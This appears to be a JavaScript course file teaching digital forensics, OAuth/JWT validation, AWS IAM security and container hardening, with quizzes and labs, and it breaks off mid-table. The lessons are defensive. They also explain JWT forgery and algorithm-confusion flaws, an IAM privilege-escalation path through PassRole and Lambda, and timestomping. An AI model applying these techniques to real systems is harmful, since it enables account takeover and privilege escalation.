(() => { const R = String.raw;

HB.ch({ id: 'forensics', part: 7, title: 'Digital Forensics', en: 'Digital Forensics Basics',
goals: ['প্রমাণ এমনভাবে নিতে যেন আদালতেও টেকে', 'কোন চিহ্ন কোন প্রশ্নের উত্তর দেয় জানতে', 'সময়রেখা (timeline) বানাতে', 'যা জানা যায় না তা সৎভাবে লিখতে'],
body: `
<p>Incident response জিজ্ঞেস করে “কীভাবে থামাব?” Forensics জিজ্ঞেস করে “<b>ঠিক কী ঘটেছিল, আর প্রমাণ কী?</b>” Computer-এ প্রায় কোনো কাজই চিহ্ন ছাড়া হয় না; জানতে হয় কোথায় তাকাতে হবে।</p>
${ex('গোয়েন্দার নিয়ম', 'অপরাধের ঘরে ঢুকে গোয়েন্দা প্রথমে কিছু ছোঁন না, ছবি তোলেন, দস্তানা পরেন, প্রতিটা জিনিস আলাদা ব্যাগে নাম-সময় লিখে রাখেন। Digital forensics-ও হুবহু তাই।')}
<h2>চারটা নীতি</h2>
<ol><li><b>আসলটা বদলাবেন না।</b> কপি নিয়ে কাজ।</li><li><b>Hash দিয়ে প্রমাণ করুন</b> কপি আর আসল এক।</li><li><b>Chain of custody:</b> কে, কখন, কোথা থেকে, কার হাতে।</li><li><b>অন্য কেউ একই ধাপে একই ফল পাবে।</b> তাই সব command লিখে রাখুন।</li></ol>
${code('bash: disk-এর কপি (write blocker বা read-only mount-সহ)', R`
sudo blockdev --setro /dev/sdb                        # লেখা বন্ধ
sudo dc3dd if=/dev/sdb hof=/evidence/case12.dd hash=sha256 log=/evidence/case12.log
sha256sum /evidence/case12.dd                          # log-এর hash-এর সাথে মেলান`)}
<h2>Memory: সবচেয়ে দামি, সবচেয়ে ক্ষণস্থায়ী</h2>
<p>চলমান process, খোলা connection, decrypt হওয়া code, কখনো password: যন্ত্র বন্ধ হলেই সব শেষ। Windows-এ <b>WinPmem</b> বা <b>DumpIt</b>, Linux-এ <b>AVML</b> বা <b>LiME</b> দিয়ে নিয়ে <b>Volatility 3</b> দিয়ে পড়ুন:</p>
${code('bash', R`
vol -f mem.raw windows.pstree          # process-এর গাছ
vol -f mem.raw windows.cmdline         # কী দিয়ে চালানো
vol -f mem.raw windows.netscan         # বন্ধ হওয়া connection-ও
vol -f mem.raw windows.malfind         # অন্য process-এ ঢোকানো code`)}
<h2>Windows-এ কোন চিহ্ন কী বলে</h2>
${tbl(['চিহ্ন', 'প্রশ্নের উত্তর', 'সীমা'], [
  ['<b>Prefetch</b> (<code>C:\\Windows\\Prefetch</code>)', 'Program চলেছে? কতবার, শেষ কবে?', 'Server-এ সাধারণত বন্ধ'],
  ['<b>Amcache</b>', 'File-টা ছিল? SHA-1?', 'চলেছে তার নিশ্চিত প্রমাণ নয়'],
  ['<b>ShimCache</b>', 'File-এর path দেখা গেছে', 'Reboot-এ লেখা হয়; চলার প্রমাণ নয়'],
  ['<b>$MFT, $UsnJrnl</b>', 'File কবে তৈরি, নাম বদল, মোছা', 'Journal ঘুরে মুছে যায়'],
  ['<b>LNK, Jump list</b>', 'User কোন file খুলেছে', ''],
  ['<b>SRUM</b>', 'কোন program কত byte পাঠিয়েছে (প্রায় ৩০-৬০ দিন)', 'আনুমানিক, ঘণ্টা ধরে'],
  ['<b>Browser history</b>', 'কী নামানো, কোথা থেকে', 'Private mode'],
  ['<b>Zone.Identifier</b>', 'File internet থেকে এসেছে? কোন URL?', 'কিছু archive tool রাখে না']
])}
<p>SRUM-টা মনে রাখুন। Firewall log নেই, কিন্তু প্রশ্ন “কত data গেছে?” তখন এটাই হয়তো একমাত্র উত্তর।</p>
<h2>Linux-এ</h2>
${tbl(['প্রশ্ন', 'কোথায়'], [
  ['কে login করেছে?', '<code>/var/log/wtmp</code> (<code>last -f</code>), <code>auth.log</code>, journal'],
  ['কী command?', '<code>~/.bash_history</code> (সহজে মোছা যায়, সময় নাও থাকতে পারে), auditd'],
  ['File কবে?', '<code>stat file</code>: Access, Modify, Change, Birth'],
  ['মোছা কিন্তু চলছে?', '<code>ls -l /proc/*/exe | grep deleted</code>; <code>cp /proc/PID/exe</code> দিয়ে উদ্ধার']
])}
${warn('সময়ও মিথ্যা বলতে পারে', 'Attacker file-এর modify সময় বদলাতে পারে (timestomping)। Windows-এ <code>$STANDARD_INFORMATION</code> আর <code>$FILE_NAME</code>-এর সময় না মিললে সন্দেহ। Linux-এ <code>touch -d</code> দিয়ে mtime বদলায়, কিন্তু ctime হয় এখনকার।')}
<h2>সময়রেখা: সব সুতো এক জায়গায়</h2>
${code('python: আলাদা উৎস থেকে এক timeline', R`
import json, re, csv
rows = []
for l in open("data/windows.jsonl"):
    e = json.loads(l)
    rows.append((e["@timestamp"], e["Computer"], f"EID {e['EventID']}", e.get("CommandLine") or e.get("TargetUserName") or ""))
for l in open("data/auth.log"):
    if "Accepted password" in l:
        rows.append((l[:20], "web01", "ssh", l.split("]: ")[1].strip()))
for r in csv.DictReader(open("data/flows.csv")):
    if int(r["bytes_out"]) > 500_000_000:
        rows.append((r["time"], r["src"], "flow", f"{int(r['bytes_out'])/1e9:.2f} GB -> {r['dst']}"))
for r in sorted(rows): print(" | ".join(r))`)}
<p>বড় কাজে <b>Plaso</b> (<code>log2timeline</code>) আর <b>Timesketch</b>, Windows-এ <b>KAPE</b> ও <b>Eric Zimmerman</b>-এর বিনামূল্যের tool।</p>
<h2>Report-এ তথ্য আর মতামত আলাদা</h2>
${tbl(['লিখবেন না', 'লিখবেন'], [
  ['“salma malware চালিয়েছেন”', '“salma-র account-এ ১০:০৫-এ <code>invoice.docm</code> খোলা হয় (Sysmon 1)। যন্ত্রের সামনে কে ছিলেন তা log থেকে বলা যায় না।”'],
  ['“২২ GB গ্রাহকের data চুরি”', '“২১.৮ GB বাইরে গেছে (flow)। তার ২০ মিনিট আগে Customers folder archive হয় (Sysmon 1)। দুটো একই data হওয়ার সম্ভাবনা বেশি; archive উদ্ধার হয়নি বলে নিশ্চিত নয়।”']
])}
${lab('প্রমাণ নিন, timeline বানান', `<ol><li>ওপরের Python script <code>labs/</code>-এ চালান। কত লাইন? সবচেয়ে গুরুত্বপূর্ণ ১০টা বেছে নিন।</li><li>নিজের Linux VM-এ <code>sleep 1000 &</code> চালিয়ে process নম্বর নিন। <code>/proc/PID/</code> থেকে cmdline, exe, cwd, environ পড়ুন।</li><li>একটা file বানিয়ে <code>touch -d "2020-01-01" f</code> দিন, তারপর <code>stat f</code>। কোন সময়টা আপনাকে ধরিয়ে দিল?</li><li>CyberDefenders বা Blue Team Labs Online থেকে একটা সহজ বিনামূল্যের disk/memory challenge করে write-up লিখুন।</li></ol>`)}
${oops([
  ['আক্রান্ত disk-এ tool install', 'মোছা file-এর জায়গায় নতুন লেখা', 'বাইরের USB বা EDR থেকে'],
  ['আগে reboot, পরে ভাবা', 'Memory শেষ', 'Isolate, memory, তারপর বাকি'],
  ['একটা চিহ্ন দেখে সিদ্ধান্ত', 'ShimCache মানেই চলেছে নয়', 'অন্তত দুটো আলাদা উৎস']
])}`,
sum: ['আসল ছোঁবেন না: কপি, hash, chain of custody।', 'Memory আগে, কারণ সবার আগে হারায়।', 'প্রতিটা চিহ্ন একটা নির্দিষ্ট প্রশ্নের উত্তর দেয়, তার বেশি নয়।', 'Report-এ তথ্য আর অনুমান আলাদা।'],
quiz: [
  { q: 'Disk image নেওয়ার পরে hash মেলানো হয় কেন?', o: ['দ্রুত কপি হতে', 'প্রমাণ করতে যে কপি আর আসল এক', 'Encrypt করতে', 'Malware মুছতে'], a: 1, why: 'একটা bit বদলালেও hash বদলে যায়, তাই মিললে বোঝা যায় প্রমাণ অক্ষত।' },
  { q: 'কোনটা “program চলেছে” তার ভালো প্রমাণ?', o: ['ShimCache-এ path', 'Prefetch-এ run count', 'Desktop-এ icon', 'Download folder-এ file'], a: 1, why: 'Prefetch চালানোর সময় তৈরি হয় ও সংখ্যা রাখে। ShimCache শুধু file দেখা গেছে বলে।' },
  { q: 'Linux-এ mtime ২০২০ সাল, ctime আজ। কী বোঝায়?', o: ['File পুরনো', 'সময় সম্ভবত হাতে বদলানো বা file আজ কপি/বদল হয়েছে', 'Disk নষ্ট', 'কিছু না'], a: 1, why: 'ctime সাধারণ উপায়ে পেছানো যায় না। অমিলটা তদন্তের সূত্র, একা প্রমাণ নয়।' }],
iv: [
  ['Chain of custody কী, কেন?', 'প্রমাণ কে, কখন, কীভাবে নিল ও কার কাছে গেল তার অবিচ্ছিন্ন লিখিত হিসাব। ছাড়া আদালত বা শাস্তিমূলক প্রক্রিয়ায় প্রমাণ প্রশ্নবিদ্ধ হয়।'],
  ['Windows-এ কোনো program চলেছিল কি না কীভাবে জানবেন?', 'Prefetch, 4688/Sysmon 1, Amcache (ছিল), SRUM, UserAssist। একাধিক উৎস মেলানো, আর প্রতিটার সীমা বলা।'],
  ['Live response আর dead-box forensics?', 'Live: চালু যন্ত্র থেকে memory, process, network; দ্রুত কিন্তু সামান্য বদলায়। Dead-box: বন্ধ disk-এর কপি; পূর্ণ কিন্তু memory নেই। সাধারণত দুটোই।'],
  ['Memory থেকে কী পাওয়া যায় যা disk-এ নেই?', 'চলমান ও injected code, unpack হওয়া malware, network connection, decrypt key, ভেতরের command।'],
  ['আপনার তদন্তে নিশ্চিত না হলে report-এ কী লিখবেন?', 'কী দেখা গেছে, কী অনুমান ও তার নিশ্চয়তার মাত্রা, কোন প্রমাণ নেই ও কেন, আর কী পেলে নিশ্চিত হওয়া যেত।']
]});

HB.ch({ id: 'web-identity', part: 7, title: 'OAuth, OIDC, SAML ও JWT', en: 'Modern Authentication',
goals: ['“Google দিয়ে login” আসলে কীভাবে চলে বলতে', 'JWT খুলে পড়তে ও ঠিকমতো যাচাই করতে', 'চেনা ভুলগুলো code review-এ ধরতে', 'SSO-র আক্রমণ চিনতে'],
body: `
<p>আধুনিক app নিজে password রাখে না। সে অন্য কাউকে জিজ্ঞেস করে: “এই মানুষটা কে? আর সে কি আমাকে তার calendar দেখতে দিয়েছে?” এই দুটো প্রশ্নের জন্য তিনটা নাম শুনবেন।</p>
${tbl(['নাম', 'উত্তর দেয়', 'উদাহরণ', 'চেহারা'], [
  ['<b>OAuth 2.0</b>', 'এই app কী <b>করতে পারে</b>?', '“Canva-কে আমার Drive দেখতে দাও”', 'Access token'],
  ['<b>OpenID Connect</b>', 'এই মানুষ <b>কে</b>?', '“Google দিয়ে login”', 'ID token (JWT)'],
  ['<b>SAML 2.0</b>', 'এই মানুষ <b>কে</b>? (বড় প্রতিষ্ঠান)', 'অফিসের SSO', 'সই করা XML']
])}
${ex('হোটেল', 'Reception-এ NID দেখালেন (login)। তারা একটা key card দিল (token), যেটা শুধু ৩০৫ নম্বর ঘর আর gym খোলে (scope), কাল দুপুর ১২টায় অচল (expiry)। ঘরের দরজা আপনার NID দেখে না, শুধু card দেখে। Card হারালে যে পাবে সে-ই ঢুকবে।')}
<h2>Authorization Code + PKCE: আজকের ঠিক উপায়</h2>
${seq(['Browser', 'App', 'Google (IdP)'], [
  [0, 1, 'Login চাপলাম'], [1, 0, 'IdP-তে যান + state + challenge'], [0, 2, 'Login + MFA + সম্মতি'], [2, 0, 'এক-বারের code', 'good'], [0, 1, 'code + state'], [1, 2, 'code + verifier (server থেকে)'], [2, 1, 'ID token + access token', 'good']
], 'Token কখনো browser-এর URL-এ যায় না; যায় শুধু অল্পক্ষণের code')}
${tbl(['অংশ', 'না থাকলে কী হয়'], [
  ['<code>state</code>', 'Attacker নিজের code আপনার browser-এ বসিয়ে দেয় (login CSRF)'],
  ['<b>PKCE</b> (<code>code_challenge</code>)', 'চুরি করা code দিয়ে token তুলে নেয়'],
  ['<code>redirect_uri</code> হুবহু মেলানো', 'Code attacker-এর site-এ চলে যায়'],
  ['<code>nonce</code>', 'পুরনো ID token আবার চালানো'],
  ['ছোট <code>scope</code>', 'App ভাঙলে সব data যায়']
])}
<h2>JWT খুলে দেখা</h2>
<p>JWT হলো তিন টুকরো, মাঝে dot: <code>header.payload.signature</code>। প্রথম দুটো শুধু Base64, <b>encrypted নয়</b>।</p>
${code('bash', `python3 jwt_demo.py`, R`
header : {"alg": "HS256", "typ": "JWT"}
payload: {"sub": "rina", "role": "user", "aud": "shop-api", "exp": 1798817253}  <- encrypted নয়, সবাই পড়তে পারে!
BAD  check on forged token : admin
GOOD check on forged   : rejected, bad signature
GOOD check on other app: rejected, wrong audience
GOOD check on real     : accepted, role = user`)}
<p>রিনা নিজের token খুলে <code>role</code>-এ <code>admin</code> লিখে দিল। যে app সই দেখে না, সে মেনে নিল।</p>
<h2>ঠিক যাচাইয়ের ৫টা ধাপ</h2>
${code('python (PyJWT দিয়ে, আসল কাজে এভাবে)', R`
import jwt
jwks = jwt.PyJWKClient("https://idp.example/.well-known/jwks.json")

def verify(token):
    key = jwks.get_signing_key_from_jwt(token).key
    return jwt.decode(
        token, key,
        algorithms=["RS256"],                # ১. তালিকা আমরা ঠিক করি, token নয়
        issuer="https://idp.example/",       # ২. কে দিয়েছে
        audience="shop-api",                 # ৩. আমাদের জন্যই তো?
        options={"require": ["exp", "iss", "aud", "sub"]})   # ৪. মেয়াদ, ৫. দরকারি ঘর আছে`)}
${tbl(['চেনা ভুল', 'কীভাবে ভাঙে'], [
  ['<code>alg: none</code> মেনে নেওয়া', 'সই ছাড়া token'],
  ['RS256-এর জায়গায় HS256 মেনে নেওয়া', 'সবার জানা public key দিয়েই সই বানানো যায়'],
  ['<code>aud</code> না দেখা', 'অন্য app-এর token এখানে চলে'],
  ['দুর্বল HS256 secret', 'Offline-এ আন্দাজ করে ফেলে'],
  ['<code>localStorage</code>-এ token', 'একটা XSS-এ চুরি; HttpOnly cookie ভালো'],
  ['২৪ ঘণ্টার access token', 'Logout করলেও চলে; ৫-১৫ মিনিট + refresh token rotation']
])}
<h2>JWT নাকি session?</h2>
<p>একটা সাধারণ web app-এর জন্য পুরনো <b>server-side session</b> cookie বেশির ভাগ সময় সহজ ও নিরাপদ: server-এ মুছলেই বন্ধ। JWT কাজে লাগে যখন অনেকগুলো আলাদা service-কে database না ছুঁয়ে যাচাই করতে হয়। তার দাম: সাথে সাথে বাতিল করা কঠিন।</p>
<h2>SAML-এর বিশেষ বিপদ</h2>
<ul><li><b>XML signature wrapping:</b> সই করা অংশ এক জায়গায়, app পড়ে আরেক জায়গা। পরীক্ষিত library, সব সময় update।</li><li><b>Golden SAML:</b> IdP-র signing key চুরি হলে attacker যে কারও নামে প্রমাণপত্র ছাপায়, MFA ছাড়াই। Key HSM-এ; IdP log-এ login নেই অথচ app-এ আছে, এমন অমিলে alert।</li></ul>
<h2>OAuth app-এর অনুমতি: নীরব দরজা</h2>
<p>User একবার “Allow” চাপলে app password বদলের পরেও mail পড়তে পারে। তাই: অচেনা app-এ user-এর সম্মতি বন্ধ রেখে admin অনুমোদন, মাসে একবার grant-এর তালিকা, আর <code>Mail.ReadWrite</code>, <code>offline_access</code>-এর মতো বড় অনুমতিতে alert।</p>
${lab('Token নিয়ে খেলা', `<ol><li><code>jwt_demo.py</code> চালান। <code>read_good</code> থেকে <code>aud</code> যাচাই মুছে আবার চালান। কী ঢুকে গেল?</li><li><code>alg</code> যাচাই মুছুন। এই code-এ কি তবু নিরাপদ? কেন? (ইঙ্গিত: সে সবসময় HS256 দিয়েই হিসাব করে।) তবু রাখা ভালো কেন?</li><li>নিজের Google account-এ “Third-party connections” দেখে অব্যবহৃত app সরান।</li><li>PortSwigger Web Security Academy-র বিনামূল্যের JWT lab-এর প্রথম তিনটা করুন, প্রতিটার জন্য এক লাইনের সমাধান লিখুন।</li></ol>`)}
${oops([
  ['OAuth access token দিয়ে “login”', 'অন্য app-এর token-এ ঢুকে পড়ে', 'Login-এর জন্য OIDC-র ID token'],
  ['Email দিয়ে account মেলানো, যাচাই ছাড়া', 'অন্য IdP-তে একই email বানিয়ে দখল', '<code>iss</code> + <code>sub</code> দিয়ে'],
  ['আসল token jwt.io-তে paste', 'চালু token অন্যের site-এ', 'Local-এ খুলুন'],
  ['Payload-এ গোপন তথ্য', 'যে কেউ পড়ে', 'শুধু পরিচয় নম্বর']
])}`,
sum: ['OAuth অনুমতি, OIDC ও SAML পরিচয়।', 'আজকের পথ: Authorization Code + PKCE, হুবহু redirect_uri, state।', 'JWT encrypted নয়; সই, iss, aud, exp, alg সব যাচাই।', 'Token হলো হোটেলের card: যার হাতে, তার ক্ষমতা।'],
quiz: [
  { q: 'JWT-র payload কে পড়তে পারে?', o: ['শুধু server', 'শুধু যার কাছে key', 'যার হাতে token, সে-ই', 'কেউ না'], a: 2, why: 'সাধারণ JWT (JWS) শুধু Base64। সই বদলানো ঠেকায়, পড়া নয়।' },
  { q: 'PKCE কোন বিপদ ঠেকায়?', o: ['Brute force', 'চুরি করা authorization code ব্যবহার', 'SQL injection', 'DDoS'], a: 1, why: 'Code-এর সাথে এমন একটা গোপন verifier লাগে যেটা শুধু যে app শুরু করেছিল তার কাছে আছে।' },
  { q: '<code>aud</code> না দেখলে কী হতে পারে?', o: ['Token ধীর হয়', 'অন্য app-এর জন্য দেওয়া বৈধ token এখানে চলে', 'সই ভাঙে', 'মেয়াদ বাড়ে'], a: 1, why: 'সই ঠিক থাকলেও token-টা আপনার জন্য ছিল না।' }],
iv: [
  ['OAuth আর OpenID Connect-এর পার্থক্য?', 'OAuth অনুমতি দেয় (access token, API-র জন্য), OIDC তার ওপর পরিচয় যোগ করে (ID token, app-এর জন্য)। শুধু OAuth দিয়ে login ভুল।'],
  ['JWT কীভাবে যাচাই করবেন?', 'নির্দিষ্ট algorithm, ঠিক key-তে সই, iss, aud, exp/nbf, দরকারি claim; তারপর আলাদা করে authorization। পরীক্ষিত library।'],
  ['JWT logout কীভাবে করবেন?', 'অল্প মেয়াদের access token, server-এ বাতিলযোগ্য refresh token ও rotation, জরুরি ক্ষেত্রে jti denylist। সাথে সাথে বাতিল জরুরি হলে server-side session ভাবুন।'],
  ['Authorization code flow ধাপে ধাপে?', 'App redirect করে (state, challenge), user IdP-তে login ও সম্মতি, code ফেরত, app server-to-server code + verifier দিয়ে token নেয়, যাচাই করে session বানায়।'],
  ['SSO-র security সুবিধা ও ঝুঁকি?', 'সুবিধা: এক জায়গায় MFA, বন্ধ করা সহজ, log। ঝুঁকি: একটাই ব্যর্থতার বিন্দু। তাই IdP-তে phishing-resistant MFA, admin কম, কড়া নজর, break-glass।']
]});

HB.ch({ id: 'aws-security', part: 7, title: 'AWS Security হাতে-কলমে', en: 'AWS Security',
goals: ['IAM policy পড়ে ঝুঁকি বলতে', 'একটা নতুন account-এর ভিত্তি গড়তে', 'মূল security service-গুলো কোনটা কী করে জানতে', 'Terraform-এ নিরাপদ resource লিখতে'],
body: `
<p>আগের <a href="#/ch/cloud-cspm">Cloud অধ্যায়</a> ধারণা দিয়েছে। এখানে হাত নোংরা হবে। AWS ধরছি কারণ চাকরির বিজ্ঞাপনে সবচেয়ে বেশি আসে; Azure আর GCP-তে নাম আলাদা, চিন্তা এক।</p>
<h2>IAM সিদ্ধান্ত কীভাবে নেয়</h2>
${flow([['Explicit Deny?', 'যেকোনো policy-তে থাকলে শেষ: না', 'bad'], ['SCP / RCP', 'Organization অনুমতি দেয়?', 'warn'], ['Permission boundary', 'সীমার ভেতরে?', 'warn'], ['Identity বা resource policy', 'কোথাও Allow আছে?', 'good'], ['কিছুই নেই?', 'Default: না', 'bad']], { cap: 'একই account-এর ভেতরে সরল ছবি। অন্য account হলে দুই দিকেই Allow লাগে' })}
<h2>Policy পড়া: বিপদ খুঁজুন</h2>
${code('json', R`
{ "Effect": "Allow",
  "Action": ["iam:PassRole", "lambda:CreateFunction", "lambda:InvokeFunction"],
  "Resource": "*" }`)}
<p>দেখতে নিরীহ, admin লেখা নেই। কিন্তু এই মানুষ একটা Lambda বানিয়ে তার গায়ে <b>admin role</b> লাগিয়ে চালাতে পারে, আর সেই Lambda দিয়ে নিজেকে admin বানাতে পারে। একে বলে <b>privilege escalation</b>। যেগুলো দেখলেই থামবেন:</p>
<ul><li><code>iam:PassRole</code> সাথে <code>Resource: "*"</code></li><li><code>iam:CreateAccessKey</code>, <code>iam:AttachUserPolicy</code>, <code>iam:PutUserPolicy</code>, <code>iam:UpdateAssumeRolePolicy</code></li><li>Trust policy-তে <code>"Principal": "*"</code></li><li>যেকোনো <code>"Action": "*"</code></li></ul>
${code('json: GitHub Actions-এর জন্য ঠিক trust policy', R`
{ "Effect": "Allow",
  "Principal": { "Federated": "arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com" },
  "Action": "sts:AssumeRoleWithWebIdentity",
  "Condition": { "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
      "token.actions.githubusercontent.com:sub": "repo:example-org/shop:ref:refs/heads/main" } } }`)}
<p>কোনো স্থায়ী key নেই। শুধু এই repo-র <code>main</code> শাখা ১ ঘণ্টার চাবি পায়। <code>sub</code>-এর শর্ত বাদ দিলে GitHub-এর <b>যেকোনো</b> repo ঢুকতে পারত।</p>
<h2>নতুন account-এর প্রথম দিন</h2>
<ol><li>Root: MFA, access key নেই, সিন্দুকে।</li><li>AWS Organizations; আলাদা account: security, log, prod, dev।</li><li>মানুষ ঢোকে IAM Identity Center (SSO) দিয়ে; IAM user নয়।</li><li>Organization-wide CloudTrail → log account-এর bucket, Object Lock-সহ।</li><li>GuardDuty, Security Hub, Config সব region-এ।</li><li>Account-level S3 Block Public Access; EBS default encryption; IMDSv2 বাধ্যতামূলক।</li><li>SCP: log বন্ধ করা নিষেধ, অব্যবহৃত region বন্ধ।</li><li>Budget alert, আর security contact-এর email।</li></ol>
<h2>কোন service কী করে</h2>
${tbl(['Service', 'এক কথায়', 'তুলনা'], [
  ['<b>CloudTrail</b>', 'কে কোন API ডাকল', 'CCTV'],
  ['<b>GuardDuty</b>', 'সন্দেহজনক আচরণ ধরে', 'IDS'],
  ['<b>Config</b>', 'কোন setting কবে কী ছিল', 'CSPM-এর ভিত্তি'],
  ['<b>Security Hub</b>', 'সব finding এক জায়গায়', 'Dashboard'],
  ['<b>Inspector</b>', 'EC2, container, Lambda-র CVE', 'Vulnerability scanner'],
  ['<b>Macie</b>', 'S3-তে গোপন data খোঁজে', 'DLP-র চোখ'],
  ['<b>KMS / Secrets Manager</b>', 'Key / password-এর সিন্দুক', 'HSM / vault'],
  ['<b>Access Analyzer</b>', 'বাইরের কেউ কী access পায়', 'IAM-এর আয়না']
])}
<h2>Network: দুটো firewall</h2>
${tbl(['', 'Security Group', 'Network ACL'], [
  ['কোথায়', 'যন্ত্রের গায়ে', 'Subnet-এর গেটে'],
  ['Stateful?', 'হ্যাঁ: উত্তর নিজে আসে', 'না: দুই দিকেই rule'],
  ['Deny লেখা যায়?', 'না, শুধু Allow', 'হ্যাঁ'],
  ['কখন', 'রোজকার কাজ', 'পুরো subnet-এ কিছু block']
])}
<p>SSH-এর port ২২ খোলার বদলে <b>SSM Session Manager</b>: কোনো খোলা port নেই, IAM দিয়ে access, সব session log-এ।</p>
<h2>Terraform-এ নিরাপদ bucket</h2>
${code('hcl: labs/configs/main.tf (অংশ)', R`
resource "aws_s3_bucket_public_access_block" "logs" {
  bucket                  = aws_s3_bucket.logs.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}

resource "aws_security_group" "admin" {
  name_prefix = "admin-ssh-"
  vpc_id      = var.vpc_id
  ingress {
    description = "SSH from office only"
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = [var.office_cidr]        # "0.0.0.0/0" নয়
  }
}`)}
${code('bash: deploy-এর আগে', R`
terraform fmt -check && terraform validate
trivy config .                       # বা checkov -d .
terraform plan -out tf.plan          # পড়ুন! কী মুছছে, কী public হচ্ছে?`)}
<p><b>State file</b>-এ password খোলা লেখায় থাকতে পারে। Encrypted, versioned, সীমিত access-এর bucket-এ রাখুন; git-এ কখনো নয়।</p>
<h2>Cloud-এ incident: EC2 আক্রান্ত</h2>
${flow([['Snapshot', 'EBS-এর, tag-সহ', 'warn'], ['আলাদা', 'সব বন্ধ এমন security group', 'bad'], ['Role-এর session বাতিল', 'চুরি হওয়া চাবি অচল', 'bad'], ['CloudTrail', 'ওই role কী কী করেছে', 'warn'], ['নতুন করে বানান', 'IaC থেকে, সারানো নয়', 'good']])}
${warn('Security group বদলালেও পুরনো connection চলতে পারে', 'Track হওয়া চলমান সংযোগ সাথে সাথে না-ও কাটতে পারে। তাই isolation-এর পরে যাচাই করুন; দরকারে network ACL বা instance-এর network interface ব্যবহার করুন।')}
${lab('ভাঙা cloud-এ হাত পাকান', `<ol><li>নিজের আলাদা AWS account, budget alert আগে। <b>অফিসের account-এ নয়।</b></li><li><code>flaws.cloud</code> খেলুন (বিনামূল্যে, নিজের account লাগে না)। Level 1-3 শেষ করে প্রতিটার জন্য লিখুন: ভুলটা কী, কোন setting ঠেকাত, CloudTrail-এ কী দেখা যেত।</li><li><code>labs/configs/main.tf</code> দিয়ে bucket বানান, তারপর <code>prowler aws --service s3</code> চালান।</li><li>ইচ্ছে করে একটা security group-এ <code>0.0.0.0/0:22</code> দিন, CloudTrail-এ <code>AuthorizeSecurityGroupIngress</code> খুঁজুন, তারপর <code>terraform destroy</code>।</li><li>এই চারটা নিয়ে এক পাতার write-up: এটাই project ৪।</li></ol>`)}
${oops([
  ['CI-তে স্থায়ী access key', 'Log বা fork থেকে ফাঁস', 'OIDC role'],
  ['<code>AdministratorAccess</code> “আপাতত”', 'কেউ আর কমায় না', 'CloudTrail/Access Analyzer থেকে policy বানান'],
  ['সব কিছু এক account-এ', 'Dev-এর ভুলে prod যায়', 'Account-ই সবচেয়ে শক্ত দেয়াল']
])}`,
sum: ['IAM: explicit Deny সবার ওপরে, default না।', 'PassRole + compute বানানোর ক্ষমতা = লুকানো admin।', 'স্থায়ী key-র বদলে role আর OIDC।', 'CloudTrail দেখে কে করল, GuardDuty বলে কী সন্দেহজনক, Config বলে কী বদলাল।'],
quiz: [
  { q: 'এক policy-তে Allow, আরেকটায় একই কাজে Deny। ফল?', o: ['Allow', 'Deny', 'যেটা নতুন', 'Error'], a: 1, why: 'AWS-এ explicit Deny সবসময় জেতে।' },
  { q: 'GitHub Actions থেকে AWS-এ deploy-এর সবচেয়ে ভালো উপায়?', o: ['IAM user-এর key repo secret-এ', 'Root key', 'OIDC দিয়ে সীমিত role', 'Key code-এ'], a: 2, why: 'অল্প মেয়াদের credential, নির্দিষ্ট repo ও branch-এ বাঁধা; চুরি করার মতো স্থায়ী কিছু নেই।' },
  { q: 'কে একটা bucket public করল জানতে কোথায় যাবেন?', o: ['Macie', 'CloudTrail', 'KMS', 'Route 53'], a: 1, why: 'CloudTrail-এ PutBucketPolicy বা PutPublicAccessBlock event-এ কে, কখন, কোন IP থাকে।' }],
iv: [
  ['IAM policy evaluation কীভাবে হয়?', 'Explicit Deny আগে; তারপর SCP/boundary/session policy-র সীমা; তারপর identity বা resource policy-তে Allow; কিছু না থাকলে deny। Cross-account-এ দুই দিকেই Allow।'],
  ['<code>iam:PassRole</code> কেন বিপজ্জনক?', 'নিজের চেয়ে শক্তিশালী role কোনো service-কে দিয়ে সেই service-এর মাধ্যমে সেই ক্ষমতা ব্যবহার করা যায়। Resource নির্দিষ্ট role-এ আর <code>iam:PassedToService</code> শর্তে বাঁধতে হয়।'],
  ['Security Group আর NACL-এর পার্থক্য?', 'SG যন্ত্রের, stateful, শুধু allow। NACL subnet-এর, stateless, allow ও deny, ক্রম অনুযায়ী।'],
  ['নতুন AWS account-এ প্রথম কী করবেন?', 'Root MFA, organization ও আলাদা account, SSO, organization trail আলাদা log account-এ, GuardDuty/Config/Security Hub, public access block, IMDSv2, SCP, budget alert।'],
  ['EC2 আক্রান্ত, GuardDuty বলছে credential exfiltration। কী করবেন?', 'Role session বাতিল, instance আলাদা ও snapshot, CloudTrail-এ role-এর কাজ সব region-এ, রেখে যাওয়া user/key/resource, মূল কারণ (SSRF? IMDSv1?), IaC থেকে নতুন করে বানানো।']
]});

HB.ch({ id: 'containers', part: 7, title: 'Docker ও Kubernetes নিরাপত্তা', en: 'Container Security',
goals: ['Container আর VM-এর পার্থক্য security-র চোখে বলতে', 'নিরাপদ Dockerfile লিখতে', 'Kubernetes-এর ৫টা বড় ঝুঁকি চিনতে', 'Pod-এর YAML review করতে'],
body: `
<p>Container হলো টিফিন ক্যারিয়ার: app আর তার যা যা লাগে সব এক বাক্সে, যেখানে নেবেন সেখানেই একই। কিন্তু একটা বড় কথা মনে রাখুন: <b>container কোনো পূর্ণ দেয়াল নয়।</b> সব container একই host-এর kernel ভাগ করে।</p>
${graph({ h: 250, zones: [[15, 15, 330, 220, 'VM: প্রত্যেকের আলাদা OS', 'good'], [375, 15, 330, 220, 'Container: এক kernel', 'warn']], nodes: { a: [100, 90, 'App A\nkernel A', 'info'], b: [255, 90, 'App B\nkernel B', 'info'], h: [180, 190, 'Hypervisor', 'good'], c: [450, 90, 'App A', 'info'], d: [625, 90, 'App B', 'info'], k: [540, 190, 'Host kernel\n(সবার এক)', 'bad'] }, edges: [['a', 'h', ''], ['b', 'h', ''], ['c', 'k', ''], ['d', 'k', '']], cap: 'Kernel-এ ছিদ্র বা ভুল setting থাকলে এক container থেকে পুরো host' })}
<h2>খারাপ Dockerfile, ভালো Dockerfile</h2>
${code('dockerfile: খারাপ', R`
FROM python:latest
COPY . /app
ENV DB_PASSWORD=example-not-a-real-secret
RUN pip install -r /app/requirements.txt
EXPOSE 22 8000
CMD python /app/app.py`)}
<p>৬ লাইনে ৬টা ভুল। পড়ার আগে নিজে খুঁজুন।</p>
${tbl(['লাইন', 'ভুল', 'ঠিক'], [
